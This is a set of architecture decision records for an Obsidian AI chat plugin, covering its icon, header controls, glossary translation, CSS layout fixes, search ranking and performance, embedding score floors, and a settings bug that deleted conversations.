**Verification.** +30 tests (1027 across 65 files): the snapshot (stamped, undefined for an unpriced model, preferred over a live estimate and immune to later overrides), the label rendering the stored value and date, the load-time guard on `cost`, and the import script (catalog parsing against `MODEL_CATALOG`, cost-field mapping incl. cache prices, loud failure on an unmapped model with nearby ids, the renamed-id mapping, schema failure, and the committed table round-tripping through the renderer). Earlier:  a price row for every catalog model; overrides replace only the fields given, scale cache prices with the input price, and never create a row; the load-time guard keeps finite non-negative numbers for known models and drops the rest, also through `mergeSettings` and no stale rows; cache reads at the discount and writes at the premium; the input-rate fallback for rows without cache prices; `null` for unknown models; the formatter's three regimes; the conversation sum with its unpriced count; the label segment present when enabled, absent when off or unpriced.

---

### ADR-164 — One registered icon for every entry point, drawn to Lucide's rules

**Date:** 2026-09-16
**Status:** Accepted

**Context.** Every way into Pythia — the ribbon button, eight commands, two file-menu entries and the sidebar tab — carried Lucide's `bot`. It says "a chatbot", which is the least specific thing that can be said about the plugin, and it is the same glyph any other AI plugin is likely to pick, so a ribbon with two of them tells the user nothing. It also made the task commands (summarize favorites, toggle vault context, reindex) look like entry points, because they wore the same icon as "New conversation". Across the author's three plugins the same problem repeated: each borrowed a generic Lucide glyph (or, in one case, drew a monogram) and none of them looked like they came from the same hand.

**Decision.** Pythia registers its own icon, `pythia-logo`, once in `onload()` — the Python of Delphi, a serpent winding like lines of text with a single eye. It is used by the ribbon, the entry commands (`new-conversation`, `resume-conversation`, `hub`, `send-selection-to-pythia`, `send-selection-to-pythia-with-template`), the two file-menu entries ("Chat about note/folder") and `getIcon()` of the view. Task commands do **not** wear it: they carry the Lucide icon that names the task (`star`, `library`, `refresh-cw`), so the palette distinguishes "open Pythia" from "do something in Pythia". The three sibling plugins take the same shape (one `<name>-logo` id, registered before anything names it, ribbon + entry commands + main view, task commands on descriptive icons), so the family reads as one.

**How it is drawn.** *(Amended by ADR-195: the registered icon no longer pins its stroke; it inherits Obsidian's. `assets/logo.svg` keeps stroke 2.)* On Lucide's 24-unit grid at stroke 2 with round caps and joins, stroke only, `currentColor` throughout — the rules Obsidian's own icons follow, so it sits in a row of them without standing out, and follows the theme and the accent rather than carrying a colour. `addIcon` draws inside a `0 0 100 100` box, so a `<g transform="scale(4.1667)">` carries the artwork over rather than the paths being rewritten: the module keeps the designer's coordinates verbatim, the stroke scales with the group, and the same artwork ships unchanged as `assets/logo.svg`. Registration happens before `registerView`, because a leaf restored from `workspace.json` asks for its icon during layout-ready and would otherwise draw nothing.

**Guards.** `tests/pluginIcon.test.ts` checks the id, the registration, the markup (one group, a path and a circle), the 100/24 scale, the Lucide attributes, stroke-only shapes, no colour literal, and the geometry verbatim. `tests/mocks/obsidian.ts` gains a capturing `addIcon` so a test can see what was handed over. The `"bot"` string no longer appears in the codebase.

**Consequences.** The sidebar tab, the ribbon and the palette all show one mark; a user who has enabled any of the three plugins recognises the others by it. `sidebar.ts` gained an import and paid for it by collapsing the multi-line `obsidian` import to one line (1759 → 1751, ratchet lowered). Nothing about the icon depends on a theme: it is `currentColor` on Obsidian's grid, so Klartext or any other theme colours it like the icons beside it. On GitHub's dark theme the README's `<img>` of the SVG renders `currentColor` as black — accepted rather than hard-coding a colour into the asset, which the icon rules forbid.

---

### ADR-165 — The header shows what every answer is sent with

**Date:** 2026-09-16
**Status:** Accepted — revises the header order of ADR-098

**Context.** The header carried the conversation's name and the model's abbreviation. Effort and answer language — which change every answer as much as the model does — lived in the conversation settings dialog, reached through the model popover's footer: two taps, and nothing on screen said they existed. The language case was the sharpest. A fixed language, "Obsidian language" and "conversation language" send three different things to the model (an instruction naming the language, the same instruction with the UI locale filled in, and no instruction at all — ADR-148), and none of them was visible. Meanwhile rename, copy link and delete held three of seven header slots. A first design brief listed every conversation setting and asked for a status strip; the designs it produced repeated controls that already sit beside Send (template, web search, vault context) and redesigned the settings dialog, and missed the point. The brief was narrowed to three values (engineering-review #259/#260, `docs/briefs/conversation-controls.html`), and the header built from the resulting mock-up.

**Decision.** The header row is `search · name · [ctx chip] · model | effort | language · ⌄ · delete · new`.

1. **One bordered group, three tap targets.** Model opens the existing model popover. Effort and language each open a short picker for that value alone — anchored under the segment on desktop, the bottom action sheet on mobile, the same split as the Send menu. A choice applies at the tap: the header repaints before the save, with no Save button and no detour through the dialog.
2. **Show what is sent, resolved.** The segment reads `Hoch`, `DE`, `AUTO` — never "Standard". `obsidian` shows the resolved locale code (unknown → `EN`, as the prompt falls back). `AUTO` is the one case with no instruction, and says so in the picker ("the model answers in the language you write in").
3. **Tint means "set for this conversation".** A plain segment follows the plugin settings; a tinted one is pinned. Each picker's first row returns to the default and stores `undefined` — principle 6, with a test that fails if it stores today's value. The header repaints when the settings tab closes, so a changed default shows immediately.
4. **A model without effort shows a dimmed dash**, and a tap says the model has no effort setting. A stored effort is kept for a later switch back but not tinted, because it is not an instruction now.
5. **Temperature and token limit stay out.** They change less often, the token warning already sits beside Send, and a 300px leaf has room for three values, not five.
6. **Rename, copy link and conversation settings move into a `⌄` menu.** Delete stays visible.
7. **Every picker explains its options in a visible line**, not a tooltip — most use is on a phone.

**Structure.** `ui/instructionState.ts` is the one resolution (conversation → setting → model support) and is pure; the header only paints it. `ui/choicePicker.ts` is the one picker (principle 4) and owns `placeBelow`, which the model popover now uses instead of its own copy. `ActionSheetItem` gained `detail` and `active` so the mobile sheet shows the same rows.

**Rejected.** A status strip of every conversation setting (repeats the composer toolbar; it was what the first brief asked for, and the wrong ask). One combined control opening a three-part panel (two taps again for the value you want). Showing "Standard · Hoch" in the header (long, and "Standard" is the word that hid the value). Tinting by "an instruction is active" rather than "pinned" (would not tell a user why a value changed when the global setting did).

**Consequences.** `HeaderController.updateModelBadge` → `updateInstructions`, `onModelBadgeClick` → `openConversationSettings`. The header's title truncates first on a narrow leaf; within the group only the model name may. The settings dialog is unchanged and still edits the same fields. +17 tests (1046 across 68 files): the two resolvers, and the header — resolved values, tint, picker writes, default → `undefined`, dimmed dash, repaint on a changed default, the menu.

---

### ADR-166 — Glossary definitions read in the conversation's language

**Date:** 2026-09-16
**Status:** Accepted — narrows ADR-148's "AUTO adds no instruction" for two prompts

**Context.** A term's definition is written once, at the first lookup, in whatever language that conversation resolved to, and the vault-first rule (ADR-136) then shows that text everywhere. Two things made this read as "the glossary is in English". First, the default language setting is AUTO, which adds no instruction; in a chat turn that lets the model follow the user, but `defineTerm`'s prompt is itself English, so the model answered in English even for a German passage — and the note kept it. Second, a term met later in a conversation of another language showed the stored text regardless. The expectation is that text follows the language setting.

**Decision.** Four parts, each confirmed by the user against alternatives.

1. **Translate at display, cache in the note.** When an anchor opens, the definition is shown in the conversation's language. If the stored definition is in another language, it is translated once (`BaseProvider.translateDefinition`, fast model) and written into the term note as `definition_<lang>`. The note stays the single source of truth; the cache syncs, is a column in a Base, and a wrong translation is corrected where the definition is.
2. **Under AUTO, the target is the language of the answer the term was tapped in.** It is detected locally (`services/languageDetect.ts`, function words), because a model call per opened anchor would put latency on the one interaction that must be instant. When the text is too short or mixed to tell, detection returns `null` and nothing is translated — unknown is never a guess.
3. **Hand-written definitions are translated too, and every translation says so** (`translated from DE` in the meta line). The user's own words are never silently replaced by the model's.
4. **Fix the source as well.** Under AUTO, `defineTerm` and `describePerson` now instruct "write the definition in the language the passage is written in". This departs from ADR-148's rule on purpose and only here: the rule's reasoning — silence lets the model follow the conversation — does not hold for a prompt written in English. New entries record their `language`.

**Cache validity.** `translated_from` holds an FNV-1a hash of the definition the translations were made from. A regenerate, or a hand edit of the body, changes the hash; every cached language is then stale, and the next translation deletes them all before writing the new one (`applyTranslation`), so a stale language cannot survive beside a fresh one. `mergeEntry` carries translations and the hash through a re-lookup untouched; `entryFrontmatter` never writes them — `GlossaryService.translate` is the only writer. Because Obsidian re-parses the written frontmatter asynchronously, the service also keeps this session's translations in memory, keyed by term, language and hash.

**What is not translated.** The term title (it is the word as it appears in the text, and marks match it), the aliases, and the context quotes (verbatim attestations; a translated quote is no longer one).

**Display.** The anchor never shows the stored text and then swaps it: while a translation runs, the body is a faint italic `Translating to EN…`. If the call fails or returns nothing, the stored definition is shown unmarked and a Notice says why (principle 2).

**Rejected.** A plugin-side cache file (does not sync, invisible to Bases, not editable). A body section per language (not a Base column; notes grow long). Obsidian's UI language as the AUTO target (predictable, but a German user reading an English conversation would get German definitions under English answers). A model call to detect the passage's language (latency on every open). Translating the stored definition in place (would destroy the original and make a second translation a translation of a translation).

**Consequences.** A term note can carry `language`, `translated_from` and one `definition_<lang>` per language read. `GlossaryEntry` gains `language`, `definitionTranslations`, `translatedFrom`. `LLMProvider`/`LLMRouter` gain `translateDefinition`. +23 tests (1069 across 69 files): the detector (seven languages, the short-definition overlap, a quoted English phrase, refusal on short or mixed text), frontmatter read and write, cache validity by hash, stale-language clearing, the target rule, the merge, both prompts under AUTO and a named language, and the anchor's four states — translated and marked, same language with no call, failure falling back unmarked, placeholder while pending.

---

### ADR-167 — The strip under the composer, measured: core pads every view, a theme added a reserve, core's fade painted it

**Date:** 2026-09-16
**Status:** Accepted — closes the thread of ADR-132, 134, 135, 146, 147

*(The three CSS rules and `tests/leafInset.test.ts` landed with the icon branch; the reasoning below was dropped by that merge and is restored here. Numbered 167 because 165 and 166 were taken while the branch was open.)*

**Context.** ADR-147 ended with a promise: if any strip survived the leaf-container fix, "I will instrument rather than guess again." One survived. On the phone, with Klartext, Send hung about 56px above the drawer's tab selector with a lighter band across the space. This time Obsidian 1.13.7 was run under a virtual display with `--remote-debugging-port`, put into phone emulation (`app.emulateMobile(true)`, 393x852, `is-phone`), the vault carried the built plugin and the theme, and the drawer was measured with `getBoundingClientRect` and `getComputedStyle`, before and after every change, in the same tab.

**What was there — three layers, none of them Pythia's.**

1. **Obsidian pads every `.view-content`.** `app.css` has `.view-content { padding: 12px }` and `.workspace-leaf-content .view-content { padding-bottom: max(var(--safe-area-inset-bottom), var(--size-4-8)) }` at (0,2,0): 32px on a desktop, the home indicator's 34px on a phone. Measured under the default theme on the desktop: `.pythia-view` computed `12px 12px 32px`. **This is ADR-147's "8 left, 8 right, 34 bottom"** — the sides and the home-indicator number, from one core rule. `.pythia-view { padding: 0 }` is (0,1,0) and never won; ADR-147's `.workspace-leaf-content[data-type="pythia"] { padding: 0 }` addressed an element whose padding was already 0. Core exempts its own views by data-type: `.workspace-leaf-content[data-type="markdown"] .view-content { padding: 0 }` at (0,3,0).
2. **Klartext 1.6.1 reserved 52px on every phone-drawer view** — `body.is-phone .workspace-drawer .workspace-leaf-content > .view-content { padding-bottom: var(--touch-size-l) }` at (0,4,1) — "so the last row cannot end up under the floating selector". The selector does not float: `.workspace-drawer-inner` is a flex column, the tab container is `flex: 1`, `.workspace-drawer-tab-options` is `position: relative`, below the view in normal flow. Dead space, replacing core's 34 with 52.
3. **Obsidian's floating-nav fade painted the empty strip.** `.is-mobile.is-floating-nav .workspace-drawer .workspace-leaf-content::after`: 48px, `pointer-events: none`, `linear-gradient(to top, var(--mobile-sidebar-background), transparent)` — meant to fade a file list under floating nav buttons, applied to every drawer leaf. Over an empty reserve, with the sidebar #222 against our #1a1a1a panel, it is the band in the report.

**Decision.** Three rules beside the ADR-147 one, all scoped to our leaf by `data-type`:

```css
.workspace-leaf-content[data-type="pythia"] .view-content { padding: 0; }                       /* core's own exemption shape, (0,3,0) */
body.is-phone .workspace-drawer .workspace-leaf-content[data-type="pythia"] > .view-content { padding-bottom: 0; }  /* (0,5,1) over a theme's (0,4,1) */
.is-mobile.is-floating-nav .workspace-drawer .workspace-leaf-content[data-type="pythia"]::after { display: none; }
```

Specificity, **deliberately never `!important`**: the keyboard lift (ADR-132) writes an inline `padding-bottom` on this element and must keep winning. The theme is fixed too (Klartext 1.6.2 removes its reserve), but the plugin does not depend on it: the shape any theme would use is what the plugin out-ranks. The fade is removed only for our leaf; the composer is not a scrolling list.

**Verification, in the running app.** Phone emulation, Klartext 1.6.1, old stylesheet: `.pythia-view` padding-bottom 52px, fade `display: block`, Send 56px above the view's edge. New stylesheet, theme unchanged: 0px, `none`, Send 4px above the edge and 5px above the selector's hairline; the band gone. Klartext 1.6.2 with the old stylesheet: 34px (core's) and the fade back — which is why all three rules are the plugin's to carry. Default theme, new stylesheet: 0px, `none`, 5px. Desktop, old stylesheet: `12px 12px 32px`; new: `0px`. `tests/leafInset.test.ts` loads core-shaped rules, then `styles.css`, then a theme-shaped rule — Obsidian's order — into happy-dom and asserts the desktop and phone cascades, that another `data-type` keeps both core's and the theme's padding, that inline padding still wins, and that the `::after` rule is scoped by `data-type`.

**The method, kept.** Five ADRs guessed at this strip from screenshots and reasoned about numbers; the sixth ran the app and read three stylesheets the plugin had never read, one of them Obsidian's own. The tooling is now known: the Linux build under Xvfb with `--remote-debugging-port`, `app.emulateMobile(true)` plus a device-metrics override for the phone, `Runtime.evaluate` for the measurements, `Page.captureScreenshot` for the proof. When a symptom is "on the device", the next step is a device, emulated if need be — not a sixth reading of the same picture.

#### ADR-167 addendum — what the exemption uncovered: desktop clearance, and the keyboard lift reads Obsidian's number

**Date:** 2026-09-16

Removing Obsidian's `.view-content` padding exposed two things it had been quietly doing.

**Desktop clearance.** ADR-146 set the composer's bottom padding to 4px while core's 32px still sat below it, unseen. With that gone, Send stood 4px from the window's edge. The composer now carries `var(--s3)` (12px) at the bottom; in the phone drawer it keeps 4px, because the tab selector's pill with its own margin sits directly below. One rule, `body.is-phone .workspace-drawer .p-input-area { padding-bottom: var(--s1) }`, and a comment naming why.

**The keyboard.** On the phone the keyboard began to cover the composer's bottom row. Measured in the emulator with Obsidian's `--keyboard-height` set: `.app-container` shrinks by the keyboard, but the drawer is `position: fixed; top: 0; bottom: 0` and does not — it stays full height, its own `padding-bottom: calc(max(safe-area, 16px) - keyboard-height)` clamps to 0, and the view *grows* by 34px toward the keyboard. So a composer in the drawer is under the keyboard unless lifted. Pythia's lift (ADR-132) measured the keyboard through `visualViewport`, and on iOS that estimate is short by roughly the home indicator; core's 34px of view padding had been covering the difference. Obsidian publishes the authoritative number: `--keyboard-height`, from the native keyboard frame, and draws its own editing toolbar at `100vh - keyboard-height`. `keyboardOverlap` now takes `keyboardHeight` too and lifts by the larger of the two estimates; it is 0 whenever no keyboard is open, so it can never pad the panel at rest (the ADR-132 invariant). `watchViewport` also listens to Obsidian's `keyboardWillShow` / `keyboardWillHide` window events (allow-listed in ESLint with the reason) and measures once more after the 300 ms animation, since the variable can land after the event. The conversation panel's list passes the same number through `readKeyboardHeight()`.

**Verification.** Emulator, phone drawer, `--keyboard-height: 300px` and the event dispatched: the composer's bottom moves from 744 to the keyboard's top at 552, and back when the variable returns to 0. Desktop: Send 12px above the leaf's edge. The device numbers themselves — how far short the visual viewport falls on a given iPhone — are not known from here; what is known is that Obsidian's number is the one Obsidian trusts for its own toolbar.


### ADR-168 — Search matches by degree, and widens along the note dimension

**Date:** 2026-09-17
**Status:** Accepted — revises ADR-107's ranking; leaves ADR-143's pick mode untouched

**Context — two defects, one surface.**

**1. Matching was one-directional.** `tokenMatches` accepted a candidate token only when it equalled the query token or **started** with it. That answers the as-you-type case ("kayak" → "kayaking") and nothing else, so two everyday searches came back empty with no way to tell they had:

| Typed | Stored | Before |
|---|---|---|
| `bound` | `boundaries` | hit |
| `boundaries` | `bound` | **miss** |
| `Vertrag` | `Mietvertrag` | **miss** |

The second row is the one that matters here. German compounds are **head-final** — the word being searched for sits at the *end* of the compound — so a prefix rule can never find them. Neither case is fixable by stemming: a stemmer is language-specific, lossy on compounds, and cannot be corrected by hand.

**2. Search only ever looked at conversation text**, while the thing people actually remember about a conversation is often the note they had open in it. Those paths are already persisted — `Message.attachedNotes`, `Message.sources` (`kind: "vault"`), `Message.templateId` — and search ignored all three.

**Decision 1 — one graded matching rule, in one place.** `services/tokenMatch.ts` returns a *strength*, not a boolean: exact `1`, prefix `0.9`, infix `0.6` (the compound case), reverse prefix/suffix `0.5`. The caller multiplies the token's IDF weight by it, so a compound hit is a real hit that still ranks below the word the user typed. Boolean matching could not express that — an infix hit on a rare token would outrank an exact hit on a common one.

**The length floors are the whole safety story.** A 2–3 character stopword ("in", "der") reverse-matches every long query token; without `MIN_REVERSE_HEAD`/`MIN_REVERSE_TAIL`/`MIN_INFIX_QUERY` the result set becomes the corpus, which is the same as no search at all. The tail floor is higher than the head floor because a compound's tail is where the accidents live: "Mietvertrag" ends with "trag" as well as with "vertrag".

**A loosened rule needs a floor at the other end too.** `score > 0` stopped being a sufficient filter the moment weak matches were possible, so `applyRelevanceFloor` drops anything below 15% of the best score. **Relative, not absolute**: IDF weights move with corpus size, and an absolute cut-off would mean different things in a 20- and a 2000-conversation vault.

`bestMatchSnippet` goes through the same function. A second, stricter copy of the matching rule is how a row surfaces on a compound hit and then shows no snippet — silence where an explanation belongs.

**No edit distance.** Typo tolerance is a separate decision with its own noise budget and its own cost profile; it is not smuggled in under this one.

**Decision 2 — widen the *dimension*, not the corpus.** The tempting version was a second index: vault notes as their own result rows. It was rejected, and the reasons are the design:

- **Pythia searches conversations; Obsidian searches notes.** Rebuilding vault search inside a sidebar competes with a better tool one keystroke away.
- **Scores from two corpora are not comparable.** IDF is relative to the document set, so merging two ranked lists into one is silently arbitrary.
- A second row kind would have to answer to pick mode (ADR-143), the keyboard model, the delete control and the fork indent — none of which mean anything for a note.

So a result is always a conversation, and what widens is the **haystack**. `ConversationFields` splits the searchable text into `title` ×3 · `notes` ×2 · `summary` ×1 · `body` ×1, replacing ADR-107's hard-coded "title hit ×3" with a weight per field, and the scope selects which fields are scored. `notes` ranks near a title because a note name is a *curated* label — and unlike a summary it was written by the user, not generated.

**Attached and cited notes weigh the same.** A citation is at least as strong evidence that the conversation was about that note: the model reached for it while answering rather than merely being handed it. The note dimension therefore costs **no vault I/O at all** — every path is already in `data.json`.

**Note bodies are deliberately not in v1.** Matching note *content* needs `cachedRead` over the union of attached paths, an async loading state, and its own weight (a long note's borrowed text otherwise drowns out the conversation's own words). It is the "I remember a phrase from the note" case, which Obsidian's own search already serves. The same keyword extends to it later without new syntax.

**Decision 3 — the scope is typed into the query, not added to the chrome.** `note:` · `conv:` · `all:` (with German aliases — this is a German-first plugin), parsed by `services/searchScope.ts`. No prefix means conversations, exactly as before. An **unknown** prefix is literal text, never a failed command, so "todo: rewrite the intro" stays a search. The panel has no chrome to spare, and a filter control would have to be built, translated, made keyboard-reachable and made to survive the mobile keyboard.

**Decision 4 — an automatic widening is never silent.** Syntax nobody discovers is not a feature, so a query that returns **fewer than 3** conversation-text hits also searches the note dimension. But a widened row does not visibly contain the query anywhere, which makes it exactly the row a user cannot explain — so it is announced three ways, all reusing what the panel already has:

- an `ALSO IN NOTES` group header (`.p-history-group`, the browse listing's own component) — widened rows never mix into the text hits;
- **`via <note>` on every widened row**, a bare accent vault name in the existing sub-line, no brackets, as in the sources row (ADR-153);
- the ADR-109 chip, which solved this identical problem once already: a mode the user did not type is active, here is a label and an ✕. On a phone, where the chip is easiest to miss, one `Notice` per panel open as well.

**The rule, stated so a test can fail in the forbidden direction: the chip announces what the user did *not* ask for.** A typed `note:` gets the `via` line but no chip and no group header — explaining back a scope the user chose themselves is noise. Widening never fires on an empty query (that is the browse listing) and never while picking a conversation (ADR-143: the panel is naming a target, and an unexplainable row is worse there than a short list).

**The chip's ✕ writes `conv: ` into the box** rather than flipping a hidden flag. The grammar is the control, so the undo is also where the user discovers the grammar exists.

**Consequence.** `rankConversations` takes fields and a scope instead of haystacks; `buildConversationHaystack` is gone — one builder per fact. The command-palette modal (`ConversationSuggestModal`, which ADR-143 kept for entry points that can run with no view open) shares the same `searchConversations`, so the palette gained the scope grammar, the widening and the `via` line for free. The panel's per-keystroke cost is unchanged: fields are memoized for the life of the overlay exactly as tokens were (ADR-161's principle 5), and the second ranking pass runs only in the thin-result case. +50 tests (1128 across 72 files).

**What this does not do.** It does not find a note never discussed; it does not tolerate typos; it does not match text inside a note. The first is Obsidian's job, and the other two are named above as later work behind the same keyword.


### ADR-169 — The related-conversations floors are measured, per model; and the index warms in the background

**Date:** 2026-09-17
**Status:** Accepted — revises ADR-109's scoring constants; the tool is `scripts/measure-related.mjs` (PR #147)

**Context.** Related conversations (ADR-109) ranked by max-pairwise cosine against three hard-coded floors — `strict 0.5` / `balanced 0.35` / `loose 0.2` — shared by two models whose score distributions had never been compared. Nobody could say what 0.35 *meant* on either model, which made every proposed change to the scoring a matter of taste. Three hypotheses were on the table: the floors are wrong; matches are driven by title+summary boilerplate; max-pairwise should become a mean of the top k.

**So it was measured first.** `scripts/measure-related.mjs` reads a real `data.json`, embeds with `@huggingface/transformers` in Node, and imports the REAL `conversationChunks`, `quantize` and `cosine` from the TypeScript sources — a reimplementation of the chunker would have measured a different system. Run on a 24-conversation vault, 554 chunks, 276 pairs, against both models. **The decision rules were written down before the numbers were read**, which is the only reason the refutations below were accepted rather than explained away.

**Finding 1 — the default floor was below the noise floor.**

| | multi | en |
|---|---|---|
| p50 of ALL pair scores | 0.462 | 0.341 |
| p90 | 0.643 | 0.567 |
| best-neighbour p50 | 0.751 | 0.671 |
| median results at `balanced` 0.35 | **19 of 23** | **11 of 23** |

`balanced = 0.35` sits *below the median score of a randomly chosen pair* on the default model. It was not filtering; it was listing. Even `strict` returned a third of the vault.

**Finding 2 — per-model floors are justified, by the pre-registered rule.** The rule was "a p90 gap above 0.05". It is **0.076** — and three independent estimators (p90, best-neighbour median, the floor calibrated for ~5 results) all put the offset at **~0.08**. The multilingual model scores every pair hotter, as paraphrase-multilingual models do. One shared constant therefore meant two different features depending on a dropdown in a different part of settings. The floors now live on the model (`EMBEDDING_MODELS[...].relatedFloors`), anchored to each model's own p75/p90/p95: **multi 0.55 / 0.65 / 0.75**, **en 0.45 / 0.57 / 0.67**.

**Finding 3 — the boilerplate hypothesis was wrong.** Predicted: >30% of winning pairs would be lead-chunk-to-lead-chunk, because summaries share one generated register (ADR-141's `SUMMARY_RULES`). Measured: **2.2%** (multi) and **0.4%** (en). Max-pairwise is matching content, not prompt style.

**Finding 4 — top-k mean was cancelled.** Its justification was Finding 3, which died. And independently: switching to mean-of-top-3 changes the #1 neighbour for **0 of 24** conversations on multi and 3 of 24 on en, with no evidence the reshuffle is an improvement. A change that is a no-op on one model and unexplained churn on the other does not get written.

**Finding 5 — an unpredicted one: the cold first click.** 554 chunks took **135s** through onnxruntime-node (~4 chunks/second); the English model is **4.4× faster** at 30.5s. At 23 chunks per conversation, a 200-conversation vault is **~19 minutes** cold — and the app runs WASM, not the native runtime, so slower, and on the iframe fallback (ADR-126) that is the UI thread. The first click on a grown vault was not slow; it was unusable. This outranked the floors.

**Decisions.**

1. **Per-model floors, on the model.** `relatedMinScore(preset, modelId)`. A constant that describes a model belongs next to it, and a test requires a floor for every preset of every catalog entry — a model added without floors would silently inherit another's numbers, which is the bug this ADR exists to fix. The cross-model assertion is **directional** (multi > en at every preset), so a re-measurement that moves the numbers does not break the suite; only a re-measurement that reverses the relationship does.
2. **Vault RAG keeps the old constants.** `VaultRagService` shared `relatedMinScore`, but it scores a query against note chunks, not a conversation against conversations — this ADR measured nothing about it. Retuning it on data that does not describe it would be guessing with extra steps, so `vaultRetrievalMinScore` keeps 0.5 / 0.35 / 0.2 and a test fails if the two are merged again. **Measure it separately before touching it.**
3. **A result limit, which now matters more than the floor.** `getRelated` always accepted `limit` and nothing ever passed it. The number of pairs clearing a fixed cosine grows **linearly with vault size**, so without a cap the list length is a function of how big the vault is rather than of relevance. Floor is the quality gate; `RELATED_RESULT_LIMIT = 20` is the screenful.
4. **Background warm at layout-ready**, in `services/embedding/warmIndex.ts`, so the first click is a ranking pass. Three guards, each load-bearing and each unit-tested because `main.ts` is excluded from coverage: **an index must already exist** (a missing `.bin` means the model was never downloaded, and a ~100 MB download nobody asked for at launch is not a warm), **desktop only** (the iframe fallback is the UI thread), and **two conversations minimum**. Fail-open and silent — the one catch in this codebase where silence is right, and it is logged rather than inferred (principle 2). The provider is built with `silent: true` so the "preparing the model" Notice does not fire for work the user did not request.
5. **A cancellable sync.** `sync(conversations, { signal })` aborts between conversations, and **commits what it already embedded before rethrowing**, so a cancelled cold build leaves the next one less to do rather than starting over. The panel aborts on close, on leaving related mode, and on the first keystroke of a search; an abort is the panel's own doing, so it reports nothing. The coalescing `await this.syncing` swallows rejections — a waiter must not inherit the previous caller's cancellation.

**What is NOT decided, deliberately.** Percentile-based floors — the striking part of the data is that the floors calibrated for ~5 results land at roughly the **p75–p78 of each model's own distribution**, i.e. the same *percentile* ports across models where the same *constant* does not. That is the better design, and it needs a second vault to confirm before it replaces three constants with a runtime computation. Engineering-review #269.

**Scope of the evidence, stated plainly.** One vault, 24 conversations, 276 pairs. The p90 *gap* is a property of the models and generalises. The absolute constants are a first estimate from one corpus — which is exactly why the percentile idea stays open rather than being ruled out, and why the numbers are recorded here with the command that produced them.

**Consequence.** `main.ts` crossed the 600-line ceiling and was split rather than grandfathered (`warmIndex.ts`, `host/workerBundleUrl.ts` — 590 → 599). +16 tests (1144 across 73 files).


### ADR-170 — The search panel's cost stops scaling with the vault

**Date:** 2026-09-17
**Status:** Accepted — completes ADR-168; the benchmark is `scripts/bench-search.mjs`

**Context.** ADR-168 shipped graded matching and the note dimension without measuring what a keystroke costs. ADR-169 then established the habit of measuring before tuning, so the same question was put to the search panel. Measured with the real functions on a synthetic corpus, one keystroke = rank + render:

| Vault | Rank | Snippets | Total per keystroke |
|---|---|---|---|
| 24 conversations | 1.0 ms | 14.5 ms | 15.6 ms |
| 200 | 0.4 ms | 84.8 ms | 85.2 ms |
| 500 | 0.8 ms | **398.1 ms** | **398.9 ms** |

**Ranking is free.** The graded `matchStrength`, the per-field scoring and even the second ranking pass when auto-widening cost under 1 ms together — the things most likely to be "optimized" on instinct were never the cost. `bestMatchSnippet` was 99% of it, through two compounding mistakes:

1. **It re-tokenized every line of every message on every keystroke.** Lines do not change between keystrokes; only the query does.
2. **The result list was uncapped**, so every match rendered a row, and every row ran a full snippet scan over its whole conversation.

**Decision 1 — cache the line tokens, on the fields, lazily.** `ConversationFields.lines` is `null` until the first snippet request for that conversation. Eager construction was rejected: line tokens are by far the largest thing this module produces (every line keeps its own array *and* its text, where the scored fields are deduped token sets), and building them for the whole corpus on panel open would trade a per-keystroke cost for a permanent memory one on a device that may be a phone. Only conversations that actually render ever pay, and at most `SEARCH_RESULT_LIMIT` of them do.

`bestMatchSnippet` therefore **requires** the conversation's fields rather than taking them optionally. An optional cache is a slow path that survives, and this is the call that runs once per rendered row per keystroke.

**Decision 2 — cap the rendered rows at 20**, in the pure layer so the panel and the command-palette modal inherit it together. This is ADR-169's argument applied to the surface it was not applied to: *the number of conversations matching a short query grows with the corpus, so an uncapped list makes cost a function of vault size rather than of relevance.* The cap slices an already-sorted list, so the best rows survive it, and it is applied **after** the widen decision — which fires below `WIDEN_MIN_RESULTS`, far under the cap, so capping can never change it. A test asserts both.

**Result**, from `scripts/bench-search.mjs`, worst keystroke while typing a word one character at a time:

| Vault | Before | After | Rows |
|---|---|---|---|
| 24 | 15.6 ms | 19.4 ms | 20 |
| 200 | 85.2 ms | 15.9 ms | 20 |
| 500 | **398.9 ms** | **10.5 ms** | 20 |

The point is not the multiple, it is the **shape**: the cost no longer grows with the vault. What remains is paid once on panel open (`fields`, 118 ms at 500 conversations) and on the first keystroke that renders a given conversation.

**A type that stopped a future bug.** Adding `lines` to `ConversationFields` broke `Record<keyof ConversationFields, number>` for `FIELD_WEIGHTS` — the compiler correctly refusing to let a cache slot become a weighted field. Rather than widen the record, the scored keys got their own name: `ScoredField`. A new cache slot can now be added without the type system asking what its search weight is.

#### ADR-170 addendum — three defects found reviewing ADR-169's own diff

Reviewing the previous day's merge rather than trusting it turned up three, all in code written hours earlier:

1. **The background warm read the entire index to ask whether it existed.** `VaultIndexStore.read()` does `exists()` then `readBinary()`; the warm used only the null check. On a large vault that is several megabytes decoded and discarded at every launch. `exists()` now answers the question it was asked.
2. **The warm's timer outlived the plugin.** `window.setTimeout(...)` with nothing cancelling it: disabling the plugin inside the delay ran the warm against a torn-down instance. It is now registered for teardown — the convention the same file demonstrates a hundred lines below.
3. **`warmIndex` stated its own guard twice** — an early return for the cheap half plus `shouldWarmIndex` for all of it. The cheap pre-check is right (it avoids a disk call on mobile), but a rule in two places drifts. Split into `canWarmBeforeIndexCheck`, which `shouldWarmIndex` composes, with a test asserting the two can never disagree.

Also: `DEFAULT_MIN_SCORE` was exported and used nowhere outside its own module — now private, because an exported constant invites a second source of truth. And `tokenScore` allocated a notes array for every (conversation × query token) pair even under the default scope, which never scores notes; it is now allocated on first match.

**The lesson worth keeping:** the ADR-169 diff was reviewed, tested and green, and it still carried a megabyte-per-launch read and a timer leak. Measuring the thing you changed does not review the thing you wrote.

---

### ADR-171 — A number being typed is not a setting, and lowering the cap is a deletion

**Context.** A user set the conversation history limit ("Gesprächsverlauf-Limit", `maxConversations`) to 0 — documented in both locales as *unlimited* — and was left with only the conversations that held a starred passage.

`evictConversations` is not the bug: `cap <= 0` returns the input unchanged, with a test that says so. The path to the data loss was the field, and the save behind it:

1. `settings.ts` bound every numeric field with `TextComponent.onChange`, which fires **per keystroke**, and stored any value that parsed and cleared the floor. Lowering "200" to "0" is four events — `20`, `2`, `""` (rejected), `0` — and the two intermediate ones are valid caps.
2. `saveSoon()` behind it is a 400 ms debounce. It resets on each keystroke, so it only fires mid-edit when the user pauses — deleting three digits and thinking for half a second is enough.
3. `PluginDataStore.persist()` evicted on **every** write, settings and secrets included. So a transient `2` deleted every conversation without a favorite, an open leaf or an inbound merge link, and then wrote data.json. No prompt, no notice, no undo — and the final `0` that the user actually intended arrived at an already-emptied list.

